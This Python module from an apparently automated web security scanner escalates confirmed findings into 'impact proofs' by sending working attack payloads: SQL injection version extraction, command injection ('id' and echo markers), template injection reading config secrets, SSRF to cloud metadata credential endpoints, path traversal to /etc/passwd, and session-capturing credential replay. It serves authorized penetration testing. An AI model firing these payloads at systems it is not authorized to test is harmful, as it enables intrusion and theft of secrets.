"""Exploit chaining: turn confirmed findings into *impact proofs*.

A detection says "this parameter looks injectable". An impact proof says "I
used it to make the server do X, and here is X". This module takes confirmed
findings and executes the next authorized step — always bounded and
non-destructive (a marker echo, a version string, a known file, a metadata
identity) — and records the exfiltrated proof as a new finding tagged
``impact-proof`` chained to its parent.

Nothing here is destructive: no writes, no drops, no shells, no data dumps.
Every step has a success marker; if the marker is absent, the chain reports
*attempted* honestly rather than inflating the result.
"""

from __future__ import annotations

import re
import uuid
from dataclasses import dataclass, field
from typing import Callable
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from .findings import Evidence, Finding
from .http_client import HttpClient


@dataclass
class ChainStep:
    """One authorized impact action derived from a parent finding."""

    technique: str            # e.g. "sqli-extract-version"
    description: str          # what the step does, for the report
    method: str
    url: str
    body: str | None = None
    headers: dict[str, str] = field(default_factory=dict)
    success: re.Pattern | None = None  # response regex that proves impact
    impact: str = ""          # what a success demonstrates


def _swap_param(url: str, payload: str, param_hint: str | None = None) -> str:
    """Replace the injectable-looking query parameter's value with a payload.

    Uses the parent finding's own URL so the chain fires at the *same* sink
    the detection fired at. Falls back to the first parameter, then appends
    `q` when the URL has no query at all.
    """
    parts = urlsplit(url)
    qs = parse_qsl(parts.query, keep_blank_values=True)
    if not qs:
        sep = "&" if parts.query else ""
        query = f"{parts.query}{sep}{urlencode({'q': payload})}"
        return urlunsplit(parts._replace(query=query))
    chosen = None
    if param_hint:
        for i, (k, _v) in enumerate(qs):
            if k == param_hint:
                chosen = i
                break
    if chosen is None:
        chosen = 0
    qs[chosen] = (qs[chosen][0], payload)
    return urlunsplit(parts._replace(query=urlencode(qs)))


def _param_of(url: str) -> str | None:
    qs = parse_qsl(urlsplit(url).query, keep_blank_values=True)
    return qs[0][0] if qs else None


# ---------------------------------------------------------------------------
# Chain builders — one per attack class we can safely take one step further
# ---------------------------------------------------------------------------

_VERSION_MARKERS = re.compile(
    r"(\d+\.\d+[\.\d]*-?(?:MariaDB|log)|PostgreSQL \d+|MariaDB-\d+|"
    r"Microsoft SQL Server\s+\d+|\d+\.\d+\.\d+)", re.I)


def _sqli_chains(f: Finding) -> list[ChainStep]:
    url = f.evidence.url
    param = _param_of(url)
    payloads = [
        "' UNION SELECT sqlite_version()-- -",
        "' UNION SELECT @@version-- -",
        "' UNION SELECT version()-- -",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))-- -",
        "' AND CAST(version() AS int)-- -",
    ]
    steps = []
    for p in payloads:
        steps.append(ChainStep(
            technique="sqli-extract-version",
            description="Extract the database version through the confirmed injection point.",
            method="GET", url=_swap_param(url, p, param),
            success=_VERSION_MARKERS,
            impact="Database version string exfiltrated — the injection reaches live data.",
        ))
    return steps


# Marker is COMPUTED by the shell ($((6*7)) -> 42), never present in the
# payload itself — a page that merely reflects the payload cannot match.
_CMD_MARKERS = re.compile(r"uid=\d+\(|zeroday42zeroday", re.I)


def _cmdi_chains(f: Finding) -> list[ChainStep]:
    url = f.evidence.url
    param = _param_of(url)
    payloads = [
        ";echo zeroday$((6*7))zeroday", "|echo zeroday$((6*7))zeroday",
        "&&echo zeroday$((6*7))zeroday", "$(echo zeroday$((6*7))zeroday)",
        "`echo zeroday$((6*7))zeroday`",
        ";id", "|id",
    ]
    steps = []
    for p in payloads:
        steps.append(ChainStep(
            technique="rce-marker-exec",
            description=f"Execute a marker command ({'id' if p.endswith('id') else 'echo canary'}) through the injection point.",
            method="GET", url=_swap_param(url, p, param),
            success=_CMD_MARKERS,
            impact="Command output captured in the response — remote code execution confirmed.",
        ))
    return steps


_SSTI_MARKER = re.compile(r"823543|\b49\b")


def _ssti_chains(f: Finding) -> list[ChainStep]:
    url = f.evidence.url
    param = _param_of(url)
    steps = [
        ChainStep(
            technique="ssti-arithmetic",
            description="Evaluate a large arithmetic marker to confirm server-side template evaluation.",
            method="GET", url=_swap_param(url, "{{7*7*7*7*7*7*7}}", param),
            success=re.compile(r"823543"),
            impact="Template engine evaluated attacker input as code.",
        ),
        ChainStep(
            technique="ssti-read-config",
            description="Read the application config object (Flask-style) through the template sink.",
            method="GET", url=_swap_param(url, "{{config}}", param),
            success=re.compile(r"SECRET_KEY|DEBUG|SQLALCHEMY|<Config", re.I),
            impact="Application configuration (incl. secrets) readable — full compromise path.",
        ),
    ]
    return steps


_METADATA_MARKERS = re.compile(r"ami-id|instance-id|instance-identity|iam/|local-hostname", re.I)


def _ssrf_chains(f: Finding) -> list[ChainStep]:
    url = f.evidence.url
    param = _param_of(url)
    steps = []
    for target in (
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        "http://metadata.google.internal/computeMetadata/v1/",
    ):
        steps.append(ChainStep(
            technique="ssrf-cloud-metadata",
            description=f"Pivot the SSRF into the cloud metadata endpoint ({target}).",
            method="GET", url=_swap_param(url, target, param),
            success=_METADATA_MARKERS,
            impact="Cloud instance metadata reachable — identity/credential theft path proven.",
        ))
    return steps


_PASSWD_MARKER = re.compile(r"root:.{0,4}:0:0:|\[fonts\]|\[extensions\]", re.I)


def _traversal_chains(f: Finding) -> list[ChainStep]:
    url = f.evidence.url
    param = _param_of(url)
    payloads = [
        "../../../../etc/passwd",
        "..\\..\\..\\..\\windows\\win.ini",
        "....//....//....//etc/passwd",
    ]
    return [
        ChainStep(
            technique="lfi-read-known-file",
            description=f"Read a known system file ({p}) through the traversal sink.",
            method="GET", url=_swap_param(url, p, param),
            success=_PASSWD_MARKER,
            impact="Local file read confirmed — arbitrary file disclosure.",
        )
        for p in payloads
    ]


def _cred_chains(f: Finding) -> list[ChainStep]:
    # Default credentials found → prove they yield an authenticated session.
    return [ChainStep(
        technique="creds-authenticate",
        description="Replay the discovered credentials and capture the authenticated session artifact.",
        method="POST",
        url=f.evidence.url,
        body=f.evidence.request_body or "",
        success=re.compile(r"eyJ[A-Za-z0-9_-]{8,}|\"token\"\s*:", re.I),
        impact="Credentials produce an authenticated session — account takeover.",
    )]


# (matcher, builder) — matchers look at tags/category so chains key off the
# *module's own classification*, not fragile title text.
_CHAIN_TABLE: list[tuple[set[str], Callable[[Finding], list[ChainStep]]]] = [
    ({"sqli", "blind", "json-sqli"}, _sqli_chains),
    ({"cmdi", "command-injection", "rce", "blind-cmdi"}, _cmdi_chains),
    ({"ssti"}, _ssti_chains),
    ({"ssrf"}, _ssrf_chains),
    ({"lfi", "traversal", "path-traversal"}, _traversal_chains),
    ({"default-credentials", "default-creds"}, _cred_chains),
]

# Word boundaries matter: "resource" must not match RCE, "assrf" not SSRF.
_CATEGORY_HINTS: list[tuple[re.Pattern, Callable[[Finding], list[ChainStep]]]] = [
    (re.compile(r"\bsql\b|sqli", re.I), _sqli_chains),
    (re.compile(r"\bcommand\b|\brce\b|command-injection", re.I), _cmdi_chains),
    (re.compile(r"\bssti\b|template injection", re.I), _ssti_chains),
    (re.compile(r"\bssrf\b|request forgery", re.I), _ssrf_chains),
    (re.compile(r"traversal|file-inclusion|\blfi\b", re.I), _traversal_chains),
]


def chains_for(finding: Finding) -> list[ChainStep]:
    """Derive the authorized impact steps for a confirmed finding."""
    tags = set(finding.tags or [])
    for wanted, builder in _CHAIN_TABLE:
        if tags & wanted:
            return builder(finding)
    hay = f"{finding.category} {finding.title}"
    for pattern, builder in _CATEGORY_HINTS:
        if pattern.search(hay):
            return builder(finding)
    return []


def run_chains(client: HttpClient, findings: list[Finding],
               max_steps_per_finding: int = 6) -> list[Finding]:
    """Execute impact chains for confirmed findings.

    Returns NEW findings (tagged ``impact-proof`` + ``chain:<parent-id>``).
    A step only produces a finding when its success marker matches — anything
    else stays silent, so the report never over-claims impact.
    """
    from .validation import calibrate
    out: list[Finding] = []
    for parent in findings:
        calibrate(parent)
        if parent.classification != "confirmed":
            continue  # leads/hardening are never escalated
        steps = chains_for(parent)[:max_steps_per_finding]
        for step in steps:
            try:
                r = client.request(step.method, step.url,
                                   data=step.body, headers=step.headers or None)
            except Exception:
                continue
            if r is None or step.success is None:
                continue
            body = r.text or ""
            m = step.success.search(body)
            if not m:
                continue
            # Differential proof: a marker that also appears on an
            # error page or a benign control response is page furniture
            # (e.g. a framework version string), not exfiltrated data.
            # Juice audit: bare x.y.z markers on 500 pages produced
            # three false IMPACT findings.
            if getattr(r, "status_code", 200) >= 500:
                continue
            if m.group(0) in (parent.evidence.response_body or ""):
                continue
            param = _param_of(step.url)
            if param:
                try:
                    control = client.request(
                        step.method,
                        _swap_param(step.url, "zerodaycontrol", param),
                        headers=step.headers or None)
                except Exception:
                    control = None
                if control is not None and m.group(0) in (
                        control.text or ""):
                    continue
            out.append(Finding(confidence="confirmed", 
                title=f"IMPACT: {step.impact}",
                severity="critical",
                category=f"impact-proof",
                endpoint=step.url,
                description=(
                    f"Chained from finding #{parent.id} ({parent.title}). "
                    f"{step.description} The server returned the expected "
                    f"marker ({m.group(0)!r}) — {step.impact}"
                ),
                remediation=parent.remediation,
                evidence=Evidence(
                    method=step.method, url=step.url,
                    request_headers=step.headers,
                    request_body=step.body,
                    status=r.status_code,
                    response_headers=dict(r.headers),
                    response_body=body[:600],
                ),
                tags=["impact-proof", f"chain:{parent.id}", step.technique],
            ))
            break  # first proven impact per parent is enough
    return out
